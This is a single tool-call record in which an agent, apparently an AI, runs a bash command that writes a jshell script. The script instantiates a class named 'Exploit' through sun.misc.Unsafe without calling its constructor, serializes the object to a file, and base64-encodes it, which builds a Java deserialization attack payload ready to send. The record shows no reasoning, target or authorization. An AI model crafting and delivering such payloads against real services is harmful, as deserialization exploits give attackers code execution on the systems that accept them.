# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1,2","command":"cd /tmp/exp\nprintf 'Class\u003c?\u003e c = Class.forName(\"Exploit\");\\nvar f = sun.misc.Unsafe.class.getDeclaredField(\"theUnsafe\");\\nf.setAccessible(true);\\nvar u = (sun.misc.Unsafe) f.get(null);\\nObject o = u.allocateInstance(c);\\nvar oos = new ObjectOutputStream(new FileOutputStream(\"exp.ser\"));\\noos.writeObject(o);\\noos.close();\\nSystem.out.println(\"OK\");\\n/exit\\n' \u003e cmds.jsh\njava -cp . jdk.jshell.tool.JshellRunner 2\u003e/dev/null || jshell --class-path . cmds.jsh 2\u003e\u00261 | tail -5\nls -la exp.ser 2\u003e/dev/null \u0026\u0026 base64 -w0 exp.ser \u003e exp.b64 \u0026\u0026 wc -c exp.b64","timeout":90},"identifier":"jshell_serialize_exploit"}
```

